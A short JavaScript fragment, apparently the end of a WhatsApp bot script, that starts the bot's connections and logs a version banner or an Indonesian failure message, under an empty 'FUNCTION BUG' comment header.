// ───── FUNCTION BUG ───── \\

// ───── STOP FUNCTION ───── \\
initializeWhatsAppConnections().then(() => {
    console.log(chalk.green('BASE SANZOPE VERSION 13.0!'))
}).catch(err => {
    console.error(chalk.red('❌ Gagal menjalankan bot:', err))
})
